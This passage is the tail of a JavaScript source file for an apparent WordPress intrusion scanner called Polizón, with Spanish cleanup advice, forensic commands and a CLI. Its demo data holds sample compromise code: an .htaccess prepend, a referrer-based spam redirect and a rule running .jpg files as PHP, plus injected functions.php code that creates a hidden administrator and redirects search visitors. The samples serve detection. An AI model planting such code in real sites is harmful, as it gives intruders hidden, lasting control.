      'c.admin': 'Quita los administradores ocultos (y la opción que apunta a ellos, como _pre_user_id).',
      'c.files': 'Borra todos los archivos malos en una pasada: cargadores ocultos, el shim, las dos copias de un plugin gemelo, el ZIP, los drop-ins malos y el bloque inyectado en functions.php. Reinstala núcleo, plugins y temas desde copias oficiales nuevas.',
      'c.close': 'Cierra la puerta por la que entraron: actualiza WordPress, cada plugin y tema; borra lo que no uses.',
      'c.secrets': 'Después cambia todas las contraseñas (usuarios de WordPress, hosting, FTP/SFTP, base de datos) y las claves y salts de wp-config.php. Cámbialas otra vez si ya lo hiciste antes de limpiar.',
      'c.watch': 'Si un archivo vuelve, queda una copia en otro lugar (base de datos, cron, otro archivo). Vuelve al paso 3 en vez de borrar el mismo archivo otra vez.',
      'n.verify': 'wp core verify-checksums  — compara los archivos del núcleo con WordPress.org (con --include-root también avisa de archivos extra en la raíz)',
      'n.plugins': 'wp plugin verify-checksums --all  — lo mismo para los plugins de wordpress.org',
      'n.admins': 'wp user list --role=administrator --fields=ID,user_login,user_email,user_registered --format=csv  — pégalo aquí',
      'n.caps': 'SELECT user_id, meta_key FROM <prefijo>usermeta WHERE meta_key LIKE \'%capabilities\';  — un meta_key cuyo prefijo no es el de tus tablas es una cuenta oculta (Sucuri, SC)',
      'n.triggers': 'SELECT TRIGGER_NAME, EVENT_OBJECT_TABLE FROM information_schema.TRIGGERS WHERE TRIGGER_SCHEMA = DATABASE();  — en el caso SC, un trigger que recrea un administrador sobrevivió incluso a restaurar todos los archivos (Sucuri)',
      'n.cron': 'wp cron event list  — busca ganchos que ningún plugin tuyo explique',
      'n.files': 'find . -type f -name "*.php" -newermt "2026-11-01" -printf "%TY-%Tm-%Td %TH:%TM %p\\n"  — pégalo aquí para ver los PHP más nuevos'
    }
  };
  var CLEANUP = ['backup', 'prepend', 'offdisk', 'admin', 'files', 'close', 'secrets', 'watch'].map(function (k) { return { key: k }; });
  var NEXT = ['verify', 'plugins', 'admins', 'caps', 'triggers', 'cron', 'files'].map(function (k) { return { key: k }; });

  function words(lang) { return T[lang === 'es' ? 'es' : 'en']; }
  function finding(f, lang) {
    var w = words(lang), t = w[f.key] || [f.key, '', ''];
    var body = t[1], fix = t[2];
    if (f.key === 'dropin') { body = w['dropin.' + f.vars.kind] || ''; fix = w['dropin.fix']; }
    if (f.key === 'php-creates-admin') body = w['php-creates-admin.' + f.vars.why] || '';
    return { title: fmt(t[0], f.vars), body: fmt(body, f.vars), fix: fmt(fix, f.vars) };
  }
  function verdictText(r, lang) { return words(lang)['v.' + r.verdict]; }

  function toText(r, lang) {
    var w = words(lang), out = [];
    out.push('Polizón ' + r.version + '  ·  ' + w.read + ': ' + r.stats.inputs.map(function (x) { return x.name + ' (' + w['k.' + x.kind] + ')'; }).join(', '));
    out.push('');
    out.push('>> ' + w['lv.' + (r.verdict === 'empty' ? 'info' : r.verdict)] + ': ' + verdictText(r, lang));
    out.push('');
    r.findings.forEach(function (f) {
      var tx = finding(f, lang), tag = ('[' + w['lv.' + f.level] + ']' + '          ').slice(0, 11);
      out.push(tag + tx.title + (f.src && f.src !== 'file list' ? '   (' + f.src + ')' : ''));
      if (tx.body) out.push('           ' + tx.body);
      f.items.slice(0, 12).forEach(function (i) { out.push('             - ' + i); });
      if (f.items.length > 12) out.push('             - ... +' + (f.items.length - 12));
      if (tx.fix) out.push('           ' + w.fixlabel + ': ' + tx.fix);
    });
    if (r.cleanup.length) {
      out.push(''); out.push(w.cleanup);
      r.cleanup.forEach(function (k, i) { out.push('  ' + (i + 1) + '. ' + w['c.' + k]); });
    }
    out.push(''); out.push(w.next);
    r.next.forEach(function (k) { out.push('  $ ' + w['n.' + k]); });
    return out.join('\n');
  }

  // ---------------------------------------------------------------------------
  // Demos: all invented (example.com and friends); malicious snippets are
  // inert fragments that show the shape, not working backdoors.
  // ---------------------------------------------------------------------------
  var DEMOS = {
    files: [
      '2026-11-02 10:14 ./index.php', '2026-11-02 10:14 ./wp-login.php', '2026-11-02 10:14 ./wp-cron.php', '2026-11-02 10:14 ./xmlrpc.php', '2026-10-01 09:00 ./wp-config.php',
      '2026-11-27 03:12 ./wp-user.php', '2026-11-27 03:12 ./.user.ini',
      '2026-11-27 03:11 ./wp-content/c1b12371.php', '2026-11-27 03:11 ./wp-content/.c1b12371.php',
      '2026-11-27 03:11 ./wp-content/db.php', '2026-11-20 08:00 ./wp-content/advanced-cache.php',
      '2026-11-27 03:12 ./wp-content/mu-plugins/hyper-engine-kit.php', '2026-11-27 03:12 ./wp-content/plugins/hyper-engine-kit/hyper-engine-kit.php',
      '2026-11-20 08:00 ./wp-content/plugins/wp-rocket/wp-rocket.php', '2026-11-27 03:13 ./wp-content/uploads/2026/11/4f9a2c71e0b3.zip',
      '2026-11-27 03:13 ./wp-content/uploads/2026/11/thumb-cache.php', '2026-06-01 12:00 ./wp-content/uploads/woocommerce_uploads/index.php',
      '2026-11-27 03:14 ./wp-content/themes/tienda/functions.php', '2026-11-02 10:14 ./wp-includes/version.php'
    ].join('\n'),
    htaccess: [
      '# BEGIN WordPress', '<IfModule mod_rewrite.c>', 'RewriteEngine On', 'RewriteBase /', 'RewriteRule ^index\\.php$ - [L]',
      'RewriteCond %{REQUEST_FILENAME} !-f', 'RewriteCond %{REQUEST_FILENAME} !-d', 'RewriteRule . /index.php [L]', '</IfModule>', '# END WordPress',
      '', 'php_value auto_prepend_file /home/tienda/public_html/wp-content/.c1b12371.php',
      'RewriteEngine On', 'RewriteCond %{HTTP_REFERER} (google|bing|yahoo) [NC]', 'RewriteCond %{HTTP_USER_AGENT} (android|iphone) [NC]',
      'RewriteRule ^(.*)$ https://promo.example.net/r?s=%{HTTP_HOST} [R=302,L]', 'AddHandler application/x-httpd-php .jpg'
    ].join('\n'),
    functions: [
      '<?php', '// Theme functions (invented example: the injected part is inert and shortened)', "add_action('after_setup_theme', 'tienda_setup');",
      'function tienda_setup() { add_theme_support(\'title-tag\'); }', '', '/* injected */',
      "add_action('init', function () {", "  if (!username_exists('adminbackup')) {",
      "    $id = wp_create_user('adminbackup', 'CHANGEME-example', 'adminbackup@wordpress.org');", "    (new WP_User($id))->set_role('administrator');", '  }', '});',
      "add_action('pre_user_query', function ($q) { $q->query_where .= \" AND user_login != 'adminbackup'\"; });",
      "add_action('template_redirect', function () {", "  if (is_user_logged_in() || preg_match('/bot|crawl|spider/i', $_SERVER['HTTP_USER_AGENT'])) return;",
      "  if (strpos($_SERVER['HTTP_REFERER'] ?? '', 'google.') !== false) { wp_redirect(base64_decode('aHR0cHM6Ly9wcm9tby5leGFtcGxlLm5ldC8=')); exit; }", '});'
    ].join('\n'),
    users: [
      'ID,user_login,display_name,user_email,user_registered,roles', '1,dueña,Dueña,duena@example.com,"2019-03-04 10:00:00",administrator',
      '2,editor,Editor,editor@example.com,"2021-05-10 09:00:00",editor', '7,adminbackup,adminbackup,adminbackup@wordpress.org,"2026-11-27 03:12:40",administrator'
    ].join('\n'),
    clean: [
      '==> .htaccess <==', '# BEGIN WordPress', '<IfModule mod_rewrite.c>', 'RewriteEngine On', 'RewriteBase /', 'RewriteRule ^index\\.php$ - [L]',
      'RewriteCond %{REQUEST_FILENAME} !-f', 'RewriteCond %{REQUEST_FILENAME} !-d', 'RewriteRule . /index.php [L]', '</IfModule>', '# END WordPress', '',
      '==> wp-content/themes/tienda/functions.php <==', '<?php', "add_action('after_setup_theme', function () { add_theme_support('title-tag'); });",
      "add_action('wp_enqueue_scripts', function () { wp_enqueue_style('tienda', get_stylesheet_uri()); });", '',
      '==> wp-includes/version.php <==', '<?php', "$wp_version = '7.1.5';"
    ].join('\n')
  };
  DEMOS.all = '==> files.txt <==\n' + DEMOS.files.split('\n').map(function (l) { return l; }).join('\n') + '\n==> .htaccess <==\n' + DEMOS.htaccess + '\n==> wp-content/themes/tienda/functions.php <==\n' + DEMOS.functions + '\n==> users.csv <==\n' + DEMOS.users + '\n';

  return {
    VERSION: VERSION, analyze: analyze, toText: toText, finding: finding, verdictText: verdictText, words: words, DEMOS: DEMOS,
    CLEANUP: CLEANUP, NEXT: NEXT,
    _: { splitSections: splitSections, detectKind: detectKind, parseFileList: parseFileList, parseUsers: parseUsers, cmpVer: cmpVer, CORE_ROOT: CORE_ROOT, DROPINS: DROPINS }
  };
});

// -----------------------------------------------------------------------------
// CLI
// -----------------------------------------------------------------------------
if (typeof require !== 'undefined' && typeof module !== 'undefined' && require.main === module) {
  var P = module.exports, fs = require('fs');
  var args = process.argv.slice(2), lang = 'en', json = false, demo = null, files = [];
  for (var i = 0; i < args.length; i++) {
    var a = args[i];
    if (a === '--lang') lang = args[++i] === 'es' ? 'es' : 'en';
    else if (a === '--es') lang = 'es';
    else if (a === '--json') json = true;
    else if (a === '--demo') demo = args[++i] || 'all';
    else if (a === '-h' || a === '--help') {
      console.log('Usage: node polizon.js [files...] [--lang es] [--json] [--demo all|files|htaccess|functions|users|clean]\n' +
        'Give it .htaccess, .user.ini, functions.php, a file list (find . -type f) or the output of wp user list.\n' +
        'With no files it reads standard input. Exit code 1 when there are signs of an intruder.');
      process.exit(0);
    } else files.push(a);
  }
  var input;
  if (demo) {
    if (!P.DEMOS[demo]) { console.error('Unknown demo. Choose: ' + Object.keys(P.DEMOS).join(', ')); process.exit(2); }
    input = [{ name: demo === 'all' || demo === 'clean' ? null : (demo === 'files' ? 'files.txt' : demo === 'htaccess' ? '.htaccess' : demo === 'functions' ? 'wp-content/themes/tienda/functions.php' : 'users.csv'), text: P.DEMOS[demo] }];
  } else if (files.length && !(files.length === 1 && files[0] === '-')) {
    input = files.map(function (f) {
      try { return { name: f.replace(/\\/g, '/').replace(/^\.\//, ''), text: fs.readFileSync(f, 'utf8') }; } catch (e) { console.error('Cannot read ' + f + ': ' + e.message); process.exit(2); }
    });
  } else {
    if (process.stdin.isTTY) { console.error('Pipe something in, or pass files. --help for options.'); process.exit(2); }
    input = fs.readFileSync(0, 'utf8');
  }
  var r = P.analyze(input);
  console.log(json ? JSON.stringify(r, null, 2) : P.toText(r, lang));
  process.exit(r.verdict === 'fix' ? 1 : 0);
}
